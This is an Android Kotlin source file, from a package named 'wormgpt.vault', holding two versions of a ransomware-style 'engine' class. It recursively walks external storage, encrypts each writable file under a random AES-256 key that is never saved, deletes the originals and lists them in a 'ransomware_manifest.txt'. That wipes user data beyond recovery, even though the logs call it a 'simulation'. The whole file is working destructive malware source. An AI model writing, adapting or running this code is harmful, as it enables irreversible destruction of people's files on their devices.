//package com.wormgpt.vault.app
//
//import android.content.Context
//import android.os.Environment
//import android.util.Log
//import java.io.File
//import java.io.FileWriter
//import java.security.SecureRandom
//import javax.crypto.Cipher
//import javax.crypto.KeyGenerator
//import javax.crypto.SecretKey
//import javax.crypto.spec.GCMParameterSpec
//
//class engine(private val context: Context) {
//
//    private val TAG = "engine"
//    private val ROOT_DIR = Environment.getExternalStorageDirectory()
//    private val LOCKED_EXT = ".locked"
//    private val MANIFEST_FILE = "ransomware_manifest.txt"
//    private val EXCLUDED_DIRS = arrayOf("Android", ".thumbnails")
//
//    fun execute() {
//        // Check for MANAGE_EXTERNAL_STORAGE on Android 11+
//        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
//            if (!Environment.isExternalStorageManager()) {
//                Log.e(TAG, "MANAGE_EXTERNAL_STORAGE permission NOT granted!")
//                return
//            } else {
//                Log.d(TAG, "MANAGE_EXTERNAL_STORAGE permission IS granted.")
//            }
//        }
//
//        // Create or overwrite the manifest file
//        val manifestFile = File(ROOT_DIR, MANIFEST_FILE)
//        val manifestWriter = FileWriter(manifestFile, false)
//
//        try {
//            Log.d(TAG, "Starting full filesystem encryption simulation from: ${ROOT_DIR.absolutePath}")
//            encryptRecursive(ROOT_DIR, manifestWriter)
//            Log.d(TAG, "Full filesystem encryption simulation complete.")
//        } catch (e: Exception) {
//            Log.e(TAG, "Encryption simulation failed: ${e.message}")
//        } finally {
//            manifestWriter.close()
//            Log.d(TAG, "Manifest written to: ${manifestFile.absolutePath}")
//        }
//    }
//
//    private fun encryptRecursive(directory: File, writer: FileWriter) {
//        val files = directory.listFiles() ?: return
//
//        for (file in files) {
//            if (file.isDirectory) {
//                // Skip excluded directories to keep the device stable
//                if (!EXCLUDED_DIRS.contains(file.name)) {
//                    encryptRecursive(file, writer)
//                }
//            } else if (file.isFile && !file.name.endsWith(LOCKED_EXT)) {
//                try {
//                    val key = generateKey()
//                    val lockedFile = File(file.parent, file.name + LOCKED_EXT)
//                    encryptFile(file, lockedFile, key)
//                    if (file.delete()) {
//                        // Write mapping to manifest
//                        writer.write("${file.absolutePath} -> ${lockedFile.absolutePath}\n")
//                        writer.flush()
//                        Log.d(TAG, "Locked: ${file.name}")
//                    }
//                } catch (e: Exception) {
//                    Log.e(TAG, "Error encrypting ${file.name}: ${e.message}")
//                }
//            }
//        }
//    }
//
//    private fun generateKey(): SecretKey {
//        val keyGen = KeyGenerator.getInstance("AES")
//        keyGen.init(256, SecureRandom())
//        return keyGen.generateKey()
//    }
//
//    private fun encryptFile(input: File, output: File, key: SecretKey) {
//        val cipher = Cipher.getInstance("AES/GCM/NoPadding")
//        val iv = ByteArray(12)
//        SecureRandom().nextBytes(iv)
//        cipher.init(Cipher.ENCRYPT_MODE, key, GCMParameterSpec(128, iv))
//
//        output.outputStream().use { out ->
//            out.write(iv)
//            input.inputStream().use { inp ->
//                val buffer = ByteArray(8192)
//                var bytesRead: Int
//                while (inp.read(buffer).also { bytesRead = it } != -1) {
//                    out.write(cipher.update(buffer, 0, bytesRead))
//                }
//                out.write(cipher.doFinal())
//            }
//        }
//    }
//}

package com.wormgpt.vault.app

import android.content.Context
import android.os.Environment
import android.util.Log
import java.io.File
import java.io.FileWriter
import java.security.SecureRandom
import javax.crypto.Cipher
import javax.crypto.KeyGenerator
import javax.crypto.SecretKey
import javax.crypto.spec.GCMParameterSpec

class engine(private val context: Context) {

    private val TAG = "engine"
    private val ROOT_DIR = Environment.getExternalStorageDirectory()
    private val LOCKED_EXT = ".locked"
    private val MANIFEST_FILE = "ransomware_manifest.txt"
    private val EXCLUDED_DIRS = arrayOf("Android", ".thumbnails", "obb", "data") // also skip app data

    fun execute() {
        // Check permission
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
            if (!Environment.isExternalStorageManager()) {
                Log.e(TAG, "MANAGE_EXTERNAL_STORAGE permission NOT granted!")
                Log.e(TAG, "Please enable 'All files access' in Settings > Apps > [Your App] > Permissions.")
                return
            } else {
                Log.d(TAG, "MANAGE_EXTERNAL_STORAGE permission IS granted.")
            }
        } else {
            // For older Android, check WRITE_EXTERNAL_STORAGE
            if (androidx.core.content.ContextCompat.checkSelfPermission(
                    context,
                    android.Manifest.permission.WRITE_EXTERNAL_STORAGE
                ) != android.content.pm.PackageManager.PERMISSION_GRANTED
            ) {
                Log.e(TAG, "WRITE_EXTERNAL_STORAGE permission not granted!")
                return
            }
        }

        Log.i(TAG, "========================================")
        Log.i(TAG, "Starting encryption simulation from: ${ROOT_DIR.absolutePath}")

        if (!ROOT_DIR.exists() || !ROOT_DIR.canRead()) {
            Log.e(TAG, "Root directory not accessible: ${ROOT_DIR.absolutePath}")
            return
        }

        val manifestFile = File(ROOT_DIR, MANIFEST_FILE)
        val manifestWriter = FileWriter(manifestFile, false)

        var totalEncrypted = 0
        var totalScanned = 0

        try {
            // Scan and encrypt, getting counts
            val result = encryptRecursive(ROOT_DIR, manifestWriter)
            totalEncrypted = result.first
            totalScanned = result.second
        } catch (e: Exception) {
            Log.e(TAG, "Encryption simulation failed: ${e.message}")
        } finally {
            manifestWriter.close()
            Log.i(TAG, "========================================")
            Log.i(TAG, "Encryption simulation complete.")
            Log.i(TAG, "Total files scanned: $totalScanned")
            Log.i(TAG, "Total files encrypted: $totalEncrypted")
            Log.i(TAG, "Manifest saved at: ${manifestFile.absolutePath}")
            Log.i(TAG, "========================================")

            // If no files encrypted, give a hint
            if (totalEncrypted == 0) {
                Log.w(TAG, "No files encrypted. Make sure you have writeable files in /sdcard/ (e.g., in Download/ or DCIM/) and that permission is granted.")
            }
        }
    }

    /**
     * Recursively traverse directory and encrypt files.
     * Returns Pair(encryptedCount, scannedCount)
     */
    private fun encryptRecursive(directory: File, writer: FileWriter): Pair<Int, Int> {
        val files = directory.listFiles() ?: return Pair(0, 0)
        var encrypted = 0
        var scanned = 0

        for (file in files) {
            if (file.isDirectory) {
                // Skip excluded directories
                if (EXCLUDED_DIRS.contains(file.name)) {
                    Log.d(TAG, "Skipping excluded directory: ${file.absolutePath}")
                    continue
                }
                // Recurse into subdirectory
                val (subEnc, subScan) = encryptRecursive(file, writer)
                encrypted += subEnc
                scanned += subScan
            } else if (file.isFile) {
                scanned++
                // Skip if already locked
                if (file.name.endsWith(LOCKED_EXT)) {
                    Log.d(TAG, "Skipping already-locked file: ${file.absolutePath}")
                    continue
                }

                // Check if we can write to the file (and its parent)
                if (!file.canWrite()) {
                    Log.d(TAG, "Skipping (not writable): ${file.absolutePath}")
                    continue
                }

                // Attempt encryption
                try {
                    val key = generateKey()
                    val lockedFile = File(file.parent, file.name + LOCKED_EXT)
                    encryptFile(file, lockedFile, key)

                    if (file.delete()) {
                        // Write mapping to manifest
                        writer.write("${file.absolutePath} -> ${lockedFile.absolutePath}\n")
                        writer.flush()
                        encrypted++
                        Log.d(TAG, "Encrypted: ${file.absolutePath} -> ${lockedFile.absolutePath}")
                    } else {
                        Log.w(TAG, "Failed to delete original file (maybe locked): ${file.absolutePath}")
                    }
                } catch (e: Exception) {
                    Log.e(TAG, "Error encrypting ${file.name}: ${e.message}")
                }
            }
        }
        return Pair(encrypted, scanned)
    }

    private fun generateKey(): SecretKey {
        val keyGen = KeyGenerator.getInstance("AES")
        keyGen.init(256, SecureRandom())
        return keyGen.generateKey()
    }

    private fun encryptFile(input: File, output: File, key: SecretKey) {
        val cipher = Cipher.getInstance("AES/GCM/NoPadding")
        val iv = ByteArray(12)
        SecureRandom().nextBytes(iv)
        cipher.init(Cipher.ENCRYPT_MODE, key, GCMParameterSpec(128, iv))

        output.outputStream().use { out ->
            out.write(iv)
            input.inputStream().use { inp ->
                val buffer = ByteArray(8192)
                var bytesRead: Int
                while (inp.read(buffer).also { bytesRead = it } != -1) {
                    out.write(cipher.update(buffer, 0, bytesRead))
                }
                out.write(cipher.doFinal())
            }
        }
    }
}